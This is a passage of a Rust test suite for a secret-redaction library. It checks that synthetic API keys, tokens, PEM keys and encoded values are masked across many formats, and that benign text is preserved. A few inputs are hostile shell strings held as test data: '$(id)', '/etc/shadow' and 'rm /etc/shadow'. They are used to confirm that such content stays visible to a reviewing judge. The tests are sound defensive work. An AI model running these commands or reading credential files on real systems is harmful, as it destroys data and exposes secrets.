            (r#""x.hub.signature": "synXDotQuoted99""#, "synXDotQuoted99"),
        ] {
            let out = redact_text(input);
            assert!(
                !out.contains(secret) && out.contains(MASK),
                "H866-02 leaked: {input} -> {out}"
            );
            assert_eq!(redact_text(&out), out, "not idempotent: {out}");
        }

        // B1B-02: URL-encoded bracketed keys with compound operators pass prechecks
        // (`%74%6f%6b%65%6e` == `token`, containing no plaintext secret keywords so
        // it isolates the `%5b...%5d` precheck branch).
        for op in [":=", "=>", "+=", "||=", "??=", "=", ":"] {
            let sample = format!("cfg%5B%74%6f%6b%65%6e%5D{op}synUrlEncOp99");
            assert!(
                FAST_CONTENT_PRECHECK.is_match(&sample),
                "FAST_CONTENT_PRECHECK missed {sample}"
            );
            assert!(
                FAST_REPLAY_PRECHECK.is_match(&sample),
                "FAST_REPLAY_PRECHECK missed {sample}"
            );
            let out = redact_text(&sample);
            assert!(
                !out.contains("synUrlEncOp99") && out.contains(MASK),
                "B1B-02 leaked: {sample} -> {out}"
            );
        }

        // G1B-02 / B1B-01: comparisons are never redacted across raw, obfuscated,
        // configured-key, and encoded-secret paths.
        let custom_keys = vec!["custom_secret".to_owned()];
        for cmp in [
            "Authorization==benign",
            "Authorization == benign",
            "password==benign",
            "password == benign",
            "Auth\u{200b}orization==benign",
            "p\u{200b}assword==benign",
            "p\u{0430}ssword==benign",
            "custom_secret==benign",
            "custom_secret == benign",
        ] {
            assert_eq!(
                redact_text_with_keys(cmp, &custom_keys),
                cmp,
                "comparison mutated: {cmp:?}"
            );
        }
        let ctx_custom = RedactionContext::new(&custom_keys);
        assert!(!decoded_view_contains_secret(
            "Authorization==benign",
            &ctx_custom,
            None
        ));
        assert!(!decoded_view_contains_secret(
            "password==benign",
            &ctx_custom,
            None
        ));
        assert!(!decoded_view_contains_secret(
            "custom_secret==benign",
            &ctx_custom,
            None
        ));

        // G1B-06: exact-budget fit (non-re-decodable benign text) does not falsely set `budget.exhausted`.
        let ctx = RedactionContext::new(&[]);
        let mut exact_budget = EncodedBudget {
            remaining: 16,
            exhausted: false,
            candidate_depth_exceeded: false,
        };
        assert!(!check_encoded_bytes(
            b"harmless 16byte!".to_vec(),
            1,
            &mut exact_budget,
            &ctx,
            None,
        ));
        assert_eq!(exact_budget.remaining, 0);
        assert!(!exact_budget.exhausted);

        let mut over_budget = EncodedBudget {
            remaining: 15,
            exhausted: false,
            candidate_depth_exceeded: false,
        };
        assert!(!check_encoded_bytes(
            b"harmless 16byte!".to_vec(),
            1,
            &mut over_budget,
            &ctx,
            None,
        ));
        assert_eq!(over_budget.remaining, 0);
        assert!(over_budget.exhausted);
    }

    #[test]
    fn iter2_fb_r1_fb_r2_v4_h7_comparisons_spaced_chained_and_secret_rhs() {
        // FB-R1: whitespace between `=` and `=synSecret` is an assignment, not `==`.
        assert_eq!(
            redact_text("password = =synSecret"),
            "password = <redacted>"
        );
        assert_eq!(
            redact_text("Authorization = =synAuthTok"),
            "Authorization = <redacted>"
        );

        // FB-R2: chained assignments after `==` are still scanned and masked.
        assert_eq!(
            redact_text("password==token=synSecret"),
            "password==token=<redacted>"
        );
        assert_eq!(
            redact_text("API_KEYS==x,api_key=synSecret"),
            "API_KEYS==x,api_key=<redacted>"
        );
        let ctx = RedactionContext::new(&[]);
        assert!(decoded_view_contains_secret(
            "password==token=synSecret",
            &ctx,
            None
        ));

        // V4-H7: secret-shaped comparison values are masked while benign
        // sentinels (`benign_v4`, `expected`) stay preserved unmutated.
        for (input, secret) in [
            (
                "password == synV4Secret9xK2mP7qL4zR8wN",
                "synV4Secret9xK2mP7qL4zR8wN",
            ),
            (
                "password==synV4Secret9xK2mP7qL4zR8wN",
                "synV4Secret9xK2mP7qL4zR8wN",
            ),
            (
                "Authorization == Bearer synV4Secret9xK2mP7qL4zR8wN",
                "synV4Secret9xK2mP7qL4zR8wN",
            ),
            (
                "token == 9f86d081884c7d659a2feaa0c55ad015",
                "9f86d081884c7d659a2feaa0c55ad015",
            ),
        ] {
            let out = redact_text(input);
            assert!(
                !out.contains(secret) && out.contains(MASK),
                "{input} -> {out}"
            );
            assert_eq!(redact_text(&out), out, "not idempotent: {out}");
        }
        for benign in [
            "Authorization==benign_v4",
            "password == benign_v4",
            "token == expected",
        ] {
            assert_eq!(redact_text(benign), benign, "benign comparison mutated");
        }
    }

    #[test]
    fn iter2_fb_r3_depth_overflow_masks_only_offending_candidate_without_poisoning_budget() {
        fn b64(input: &[u8]) -> String {
            const T: &[u8; 64] =
                b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
            let mut out = String::new();
            let mut i = 0;
            while i < input.len() {
                let b0 = input[i];
                let b1 = *input.get(i + 1).unwrap_or(&0);
                let b2 = *input.get(i + 2).unwrap_or(&0);
                let n = ((b0 as u32) << 16) | ((b1 as u32) << 8) | (b2 as u32);
                out.push(T[((n >> 18) & 0x3f) as usize] as char);
                out.push(T[((n >> 12) & 0x3f) as usize] as char);
                out.push(if i + 1 < input.len() {
                    T[((n >> 6) & 0x3f) as usize] as char
                } else {
                    '='
                });
                out.push(if i + 2 < input.len() {
                    T[(n & 0x3f) as usize] as char
                } else {
                    '='
                });
                i += 3;
            }
            out
        }
        let layer1 = b64(b"harmless nested payload text");
        let layer2 = b64(layer1.as_bytes());
        let layer3 = b64(layer2.as_bytes());
        let benign_after = b64(b"unrelated benign encoded message");
        let input = format!("deep={layer3} later={benign_after}");
        let ctx = RedactionContext::new(&[]);
        let out = mask_encoded_secrets(&input, &ctx, None);
        assert!(
            !out.contains(&layer3),
            "over-depth candidate must be masked: {out}"
        );
        assert!(
            out.contains(&benign_after),
            "subsequent unrelated benign candidate was over-masked due to poisoned budget: {out}"
        );
    }

    #[test]
    fn iter2_fb_r4_v2_h4_h5_h6_hmac_sig_yaml_and_urlencoded_eq() {
        // FB-R4: hmac_key1 and hmac.key_value mask without over-matching bare key.
        for (input, secret) in [
            ("hmac_key1=synHmacKey1Val", "synHmacKey1Val"),
            ("hmac.key_value=synHmacKeyVal2", "synHmacKeyVal2"),
        ] {
            let out = redact_text(input);
            assert!(
                !out.contains(secret) && out.contains(MASK),
                "{input} -> {out}"
            );
        }
        assert_eq!(redact_text("key=plain_value"), "key=plain_value");
        assert_eq!(
            redact_text("hmac_key_id=kid_12345"),
            "hmac_key_id=kid_12345"
        );

        // V2-H4: line-start sig=/signature= tokens mask while benign short words stay.
        for (input, secret) in [
            ("sig=deadbeef0123456789abcdef", "deadbeef0123456789abcdef"),
            (
                "signature=sha256=deadbeef0123456789abcdef",
                "deadbeef0123456789abcdef",
            ),
            ("ok\nsig=AbCdEf1234567890", "AbCdEf1234567890"),
        ] {
            let out = redact_text(input);
            assert!(
                !out.contains(secret) && out.contains(MASK),
                "{input} -> {out}"
            );
            assert_eq!(redact_text(&out), out, "not idempotent: {out}");
        }
        for benign in ["sig=ok", "sig=SIGTERM", "sig=15", "signature=none"] {
            assert_eq!(redact_text(benign), benign, "benign sig mutated: {benign}");
        }

        // V2-H5: YAML literal & folded block scalars (raw, commented, and JSON-embedded).
        for (input, secret) in [
            ("api_key: |\n  synYamlLit99\nnext: ok", "synYamlLit99"),
            ("api_key: >\n  synYamlFold99\nnext: ok", "synYamlFold99"),
            (
                "api_key: | # prod\n  synYamlCmt99\nnext: ok",
                "synYamlCmt99",
            ),
            (
                r#"{"yaml": "api_key: |\n  synYamlJson99"}"#,
                "synYamlJson99",
            ),
        ] {
            let out = redact_text(input);
            assert!(
                !out.contains(secret) && out.contains(MASK),
                "{input} -> {out}"
            );
            assert_eq!(redact_text(&out), out, "not idempotent: {out}");
        }

        // V2-H6: URL-encoded `%5d%3d` passes precheck and masks.
        let url_enc = "auth%5bapi_key%5d%3dsynUrlEncEq99";
        assert!(FAST_CONTENT_PRECHECK.is_match(url_enc));
        assert!(FAST_REPLAY_PRECHECK.is_match(url_enc));
        let out = redact_text(url_enc);
        assert!(
            !out.contains("synUrlEncEq99") && out.contains(MASK),
            "{out}"
        );
        assert_eq!(redact_text(&out), out);
    }

    #[test]
    fn iter2_x14_x15_x11_multiline_bs_kv_pairs_and_pem_comments_and_end_footers() {
        // X14: backslash-continuation multiline quoted values.
        let ml_double = "api_key = \"synPart1\\\nsynPart2\"";
        let out_d = redact_text(ml_double);
        assert!(
            !out_d.contains("synPart1") && !out_d.contains("synPart2") && out_d.contains(MASK),
            "{out_d}"
        );
        let ml_single = "api_key = 'synPartA\\\nsynPartB'";
        let out_s = redact_text(ml_single);
        assert!(
            !out_s.contains("synPartA") && !out_s.contains("synPartB") && out_s.contains(MASK),
            "{out_s}"
        );

        // X15: nested JSON k/v array/object pairs (both structured JSON and free text, both key orders).
        let kv_json = serde_json::json!([
            {"k": "api_key", "v": "synKvSecret1"},
            {"value": "synKvSecret2", "name": "password"},
            {"key": "token", "val": "synKvSecret3"},
            {"field": "db_pass", "value": "synKvSecret4"},
            {"name": "username", "value": "alice"}
        ]);
        let kv_redacted = redact_json(&kv_json, &[]);
        let kv_str = kv_redacted.to_string();
        for s in [
            "synKvSecret1",
            "synKvSecret2",
            "synKvSecret3",
            "synKvSecret4",
        ] {
            assert!(!kv_str.contains(s), "JSON k/v leaked {s}: {kv_str}");
        }
        assert!(kv_str.contains("alice"), "benign k/v mutated: {kv_str}");

        let kv_text = r#"[{"k":"api_key","v":"synKvText1"},{"val":"synKvText2","field":"password"},{"name":"host","value":"example.test"}]"#;
        let kv_text_out = redact_text(kv_text);
        assert!(
            !kv_text_out.contains("synKvText1") && !kv_text_out.contains("synKvText2"),
            "{kv_text_out}"
        );
        assert!(kv_text_out.contains("example.test"), "{kv_text_out}");
        assert_eq!(redact_text(&kv_text_out), kv_text_out, "not idempotent");

        // X11: comment lines inside PEM blocks & standalone PEM END footers.
        let dash = "-----";
        let comment_pem = format!(
            "{dash}BEGIN RSA PRIVATE KEY{dash}\n# production key\nMIIBVQIBADANBgkqhkiG9w0BAQEFAASC\n// chunk 2\nAT8wggE7AgEAAkEAq7BFUpkGp3XQ\n{dash}END RSA PRIVATE KEY{dash}"
        );
        let c_out = redact_text(&comment_pem);
        assert_eq!(
            c_out, MASK,
            "commented PEM block should mask whole: {c_out}"
        );

        let standalone_end = format!("{dash}END RSA PRIVATE KEY{dash}");
        assert_eq!(redact_text(&standalone_end), MASK);
        let tail_end =
            format!("prefix\nMIIBVQIBADANBgkqhkiG9w0BAQEFAASC\n{dash}END PRIVATE KEY{dash}");
        let t_out = redact_text(&tail_end);
        assert!(
            t_out.starts_with("prefix\n")
                && !t_out.contains("MIIBVQIBADANBgkqhkiG9w0BAQEFAASC")
                && !t_out.contains("END PRIVATE KEY"),
            "{t_out}"
        );
    }

    #[test]
    fn iter2_live_x14_y11_percent_bearer_fb2_03_04_06_w14_and_v15_wrapped_pem() {
        let dash = "-----";

        // 1. X14: unquoted & quoted backslash line-continuations (LF, CRLF, multi-line, mid-value, flags, custom keys).
        for (input, secrets) in [
            ("api_key=\\\nsynX14BareLf", &["synX14BareLf"][..]),
            ("api_key = \\\n  synX14Spaced", &["synX14Spaced"][..]),
            ("api_key = \\\r\n\tsynX14CrlfTab", &["synX14CrlfTab"][..]),
            (
                "api_key = \\\n  \\\n  synX14MultiLine",
                &["synX14MultiLine"][..],
            ),
            (
                "api_key = synX14Part1\\\n  synX14Part2\\\n  synX14Part3",
                &["synX14Part1", "synX14Part2", "synX14Part3"][..],
            ),
            ("api_key = \\\n  \"synX14Quoted\"", &["synX14Quoted"][..]),
            ("api_key = \\\n  'synX14Single'", &["synX14Single"][..]),
            (
                r#"{"k": "api_key=\\\n  synX14JsonEsc"}"#,
                &["synX14JsonEsc"][..],
            ),
            ("--api-key \\\n  synX14CliFlag", &["synX14CliFlag"][..]),
            (
                "env['SECRET_KEY'] = \\\n  synX14Bracket",
                &["synX14Bracket"][..],
            ),
        ] {
            let out = redact_text(input);
            for s in secrets {
                assert!(!out.contains(s), "X14 leaked {s}: {input:?} -> {out:?}");
            }
            assert!(out.contains(MASK), "X14 missing mask: {input:?} -> {out:?}");
            assert_eq!(redact_text(&out), out, "X14 not idempotent: {out:?}");
        }
        // Custom redact_keys + X14 continuation.
        let custom_keys = vec!["my_custom_key".to_owned()];
        let custom_out =
            redact_text_with_keys("my_custom_key = \\\n  synX14CustomVal", &custom_keys);
        assert!(!custom_out.contains("synX14CustomVal"), "{custom_out}");
        assert_eq!(redact_text_with_keys(&custom_out, &custom_keys), custom_out);
        // Judge surface preserves shell expressions & paths after backslash continuation.
        let judge_path = redact_file_text_with_keys("api_key = \\\n  /etc/shadow", &[]);
        assert!(judge_path.contains("/etc/shadow"), "{judge_path}");
        let judge_cmd = redact_file_text_with_keys("api_key = \\\n  $(id)", &[]);
        assert!(judge_cmd.contains("$(id)"), "{judge_cmd}");

        // 2. Y11: RFC 7230 tab-folded HTTP header continuations.
        for (input, secrets) in [
            ("Authorization: Bearer \n\tsynY11Tok1", &["synY11Tok1"][..]),
            ("Authorization: Bearer\r\n\tsynY11Tok2", &["synY11Tok2"][..]),
            (
                "Authorization: Basic \n\tdXNlcjpwYXNzd29yZA==",
                &["dXNlcjpwYXNzd29yZA=="][..],
            ),
            ("Authorization: Token \n\tsynY11Tok3", &["synY11Tok3"][..]),
            ("Authorization:\n\tBearer synY11Tok4", &["synY11Tok4"][..]),
            ("Authorization:\r\n  synY11Raw5", &["synY11Raw5"][..]),
            (
                "Authorization: Bearer \n\tsynY11P1\n\tsynY11P2",
                &["synY11P1", "synY11P2"][..],
            ),
            ("Authorization: Bearer\\n\\tsynY11Esc6", &["synY11Esc6"][..]),
            ("Bearer \n\tsynY11Stand7", &["synY11Stand7"][..]),
        ] {
            let out = redact_text(input);
            for s in secrets {
                assert!(!out.contains(s), "Y11 leaked {s}: {input:?} -> {out:?}");
            }
            assert!(out.contains(MASK), "Y11 missing mask: {input:?} -> {out:?}");
            assert_eq!(redact_text(&out), out, "Y11 not idempotent: {out:?}");
        }
        // Indented sibling header must NEVER be swallowed as an obs-fold continuation.
        let sibling_hdr = "  Authorization: Bearer\n  Host: example.test";
        let sibling_out = redact_text(sibling_hdr);
        assert!(
            sibling_out.contains("Host: example.test"),
            "sibling header swallowed: {sibling_out:?}"
        );

        // 3. Percent-encoded & `+` scheme separators (`iter2-qa-23` / `iter2-diag-23d`).
        for (input, secret, expect_keep) in [
            ("Bearer%20synPctTok01", "synPctTok01", None),
            (
                "bearer%20synPctTok02%20keep_me",
                "synPctTok02",
                Some("%20keep_me"),
            ),
            (
                "Bearer+synPctTok03&next=ok",
                "synPctTok03",
                Some("&next=ok"),
            ),
            ("Basic%20dXNlcjpwYXNz%3D%3D", "dXNlcjpwYXNz", None),
            ("Token%20synPctTok04", "synPctTok04", None),
            (
                "Authorization%3A%20Bearer%20synPctTok05",
                "synPctTok05",
                None,
            ),
            ("Bearer+ab1", "ab1", None),
        ] {
            let out = redact_text(input);
            assert!(
                !out.contains(secret),
                "pct leaked {secret}: {input:?} -> {out:?}"
            );
            assert!(out.contains(MASK), "pct missing mask: {input:?} -> {out:?}");
            if let Some(keep) = expect_keep {
                assert!(out.contains(keep), "pct ate trailer {keep}: {out:?}");
            }
            assert_eq!(redact_text(&out), out, "pct not idempotent: {out:?}");
        }
        for benign in ["Bearer%20bond", "Basic%20concepts", "Token%20expired"] {
            assert_eq!(redact_text(benign), benign, "benign pct mutated: {benign}");
        }

        // 4. FB2-03: non-JSON log with literal `\n` and leading `"` does NOT abort YAML scalar masking.
        let fb2_03 = "api_key: |\\n  \"synFb203LeadQuote\\n  synFb203SecondLine";
        let fb2_03_out = redact_text(fb2_03);
        assert!(
            !fb2_03_out.contains("synFb203LeadQuote") && !fb2_03_out.contains("synFb203SecondLine"),
            "FB2-03 aborted YAML scalar at leading quote: {fb2_03_out:?}"
        );
        assert_eq!(redact_text(&fb2_03_out), fb2_03_out);

        // 5. FB2-04: JSON string containing escaped `\"api_key\": |` finds opening unescaped `"`.
        let fb2_04 = r#"{"yaml": "\"api_key\": |\n  synFb204EscKeyVal"}"#;
        let fb2_04_out = redact_text(fb2_04);
        assert!(
            !fb2_04_out.contains("synFb204EscKeyVal") && fb2_04_out.contains(MASK),
            "FB2-04 missed JSON-escaped YAML key: {fb2_04_out:?}"
        );
        assert!(
            fb2_04_out.ends_with("\"}"),
            "FB2-04 broke JSON closing: {fb2_04_out:?}"
        );
        assert_eq!(redact_text(&fb2_04_out), fb2_04_out);

        // 6. FB2-06: label-tracking `Vec<String>` + standalone BEGIN lines only.
        let fb2_06_inline_cert = format!(
            "echo \"{dash}BEGIN CERTIFICATE{dash}\"\nMIIBVQIBADANBgkqhkiG9w0BAQEFAASC\n{dash}END RSA PRIVATE KEY{dash}"
        );
        let out_c = redact_text(&fb2_06_inline_cert);
        assert!(
            !out_c.contains("MIIBVQIBADANBgkqhkiG9w0BAQEFAASC")
                && !out_c.contains("END RSA PRIVATE KEY"),
            "FB2-06 inline cert suppressed truncated RSA key: {out_c:?}"
        );
        let fb2_06_inline_rsa = format!(
            "echo \"{dash}BEGIN RSA PRIVATE KEY{dash}\"\nMIIBVQIBADANBgkqhkiG9w0BAQEFAASC\n{dash}END RSA PRIVATE KEY{dash}"
        );
        let out_r = redact_text(&fb2_06_inline_rsa);
        assert!(
            !out_r.contains("MIIBVQIBADANBgkqhkiG9w0BAQEFAASC")
                && !out_r.contains("END RSA PRIVATE KEY"),
            "FB2-06 inline BEGIN suppressed truncated RSA key: {out_r:?}"
        );
        let fb2_06_mismatch = format!(
            "{dash}BEGIN EC PRIVATE KEY{dash}\nlog line\nMIIBVQIBADANBgkqhkiG9w0BAQEFAASC\n{dash}END RSA PRIVATE KEY{dash}"
        );
        let out_m = redact_text(&fb2_06_mismatch);
        assert!(
            !out_m.contains("MIIBVQIBADANBgkqhkiG9w0BAQEFAASC")
                && !out_m.contains("END RSA PRIVATE KEY"),
            "FB2-06 mismatched EC BEGIN suppressed RSA END: {out_m:?}"
        );
        // Fake closed block with matching standalone BEGIN+END keeps command visible.
        let fake_closed =
            format!("{dash}BEGIN PRIVATE KEY{dash}\nrm /etc/shadow\n{dash}END PRIVATE KEY{dash}");
        assert!(redact_text(&fake_closed).contains("rm /etc/shadow"));

        // 7. W14 Wave V16: all 4 core combos (`|`/`|-` x 2-/4-space) + `|+`, `>`, `>-`, `>+`,
        //    indent indicators, comments, nested under `secrets:`, and JSON-escaped `\t`.
        for style in ["|", "|-", "|+", "|2", "|-2", "|2-", ">", ">-", ">+", ">2-"] {
            for indent in [" ", "  ", "    ", "\t"] {
                let secret = "synW14BlockScalarSecret99";
                let input = format!("api_key: {style} # prod\n{indent}{secret}\nnext: ok");
                let out = redact_text(&input);
                assert!(
                    !out.contains(secret) && out.contains(MASK) && out.contains("next: ok"),
                    "W14 failed for style={style:?} indent={indent:?}: {out:?}"
                );
                assert_eq!(redact_text(&out), out, "W14 not idempotent: {out:?}");
            }
        }
        let nested_yaml = "secrets:\n  api_key: |\n    synW14NestedSecret\n  token: |-\n    synW14NestedTok\nhost: example.test";
        let nested_out = redact_text(nested_yaml);
        assert!(
            !nested_out.contains("synW14NestedSecret")
                && !nested_out.contains("synW14NestedTok")
                && nested_out.contains("host: example.test"),
            "W14 nested YAML leaked: {nested_out:?}"
        );
        assert_eq!(redact_text(&nested_out), nested_out);

        let json_tab_yaml = r#"{"yaml": "api_key: |\n\tsynW14JsonTabSecret"}"#;
        let json_tab_out = redact_text(json_tab_yaml);
        assert!(
            !json_tab_out.contains("synW14JsonTabSecret") && json_tab_out.contains(MASK),
            "W14 JSON tab YAML leaked: {json_tab_out:?}"
        );

        // 8. V15 F1: 3-line wrapped OpenSSH & PKCS#8 PEM armor end-to-end through `redact_text`.
        for wrapped in [
            format!(
                "{dash}BEGIN\nOPENSSH\nPRIVATE KEY{dash}\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAAB\n{dash}END\nOPENSSH\nPRIVATE KEY{dash}"
            ),
            format!(
                "{dash}BEGIN\nPRIVATE\nKEY{dash}\nMIIBVQIBADANBgkqhkiG9w0BAQEFAASCAT8wggE7AgEAAkEA\n{dash}END\nPRIVATE\nKEY{dash}"
            ),
        ] {
            assert!(
                FAST_CONTENT_PRECHECK.is_match(&wrapped),
                "FAST_CONTENT_PRECHECK missed wrapped PEM: {wrapped:?}"
            );
            assert!(
                FAST_REPLAY_PRECHECK.is_match(&wrapped),
                "FAST_REPLAY_PRECHECK missed wrapped PEM: {wrapped:?}"
            );
            assert_eq!(redact_text(&wrapped), MASK);
        }
    }

    #[test]
    fn iter2_seeded_x14_y11_pct_w14_property_test() {
        let mut state: u64 = 0x17E2_CAFE_4201_9999u64;
        let mut next_u64 = || {
            state ^= state << 13;
            state ^= state >> 7;
            state ^= state << 17;
            state
        };
        let yaml_styles = ["|", "|-", "|+", ">", ">-", ">+"];
        let yaml_indents = ["  ", "    ", "      ", "\t"];
        let fold_breaks = ["\n\t", "\r\n\t", " \n\t", " \r\n  ", "\\n\\t"];
        let pct_seps = ["%20", "%20", "%09", "+"];
        for case in 0usize..48 {
            let tok = format!("synProp{case}x{:08x}", next_u64() as u32);
            // X14
            let x14_nl = if case.is_multiple_of(2) { "\n" } else { "\r\n" };
            let x14_in = format!("api_key = \\{x14_nl}  {tok}\nbenign=ok");
            let x14_out = redact_text(&x14_in);
            assert!(
                !x14_out.contains(&tok) && x14_out.contains("benign=ok"),
                "{x14_out}"
            );
            assert_eq!(redact_text(&x14_out), x14_out);

            // Y11
            let fb = fold_breaks[(next_u64() as usize) % fold_breaks.len()];
            let y11_in = format!("Authorization: Bearer{fb}{tok}");
            let y11_out = redact_text(&y11_in);
            assert!(
                !y11_out.contains(&tok) && y11_out.contains(MASK),
                "{y11_out}"
            );
            assert_eq!(redact_text(&y11_out), y11_out);

            // Percent-encoded scheme
            let psep = pct_seps[(next_u64() as usize) % pct_seps.len()];
            let pct_in = format!("Bearer{psep}{tok}%20tail");
            let pct_out = redact_text(&pct_in);
            assert!(
                !pct_out.contains(&tok) && pct_out.contains("%20tail"),
                "{pct_out}"
            );
            assert_eq!(redact_text(&pct_out), pct_out);

            // W14 YAML block scalar
            let ystyle = yaml_styles[(next_u64() as usize) % yaml_styles.len()];
            let yind = yaml_indents[(next_u64() as usize) % yaml_indents.len()];
            let w14_in = format!("api_key: {ystyle}\n{yind}{tok}\nstatus: ok");
            let w14_out = redact_text(&w14_in);
            assert!(
                !w14_out.contains(&tok) && w14_out.contains("status: ok"),
                "{w14_out}"
            );
            assert_eq!(redact_text(&w14_out), w14_out);
        }
    }
}
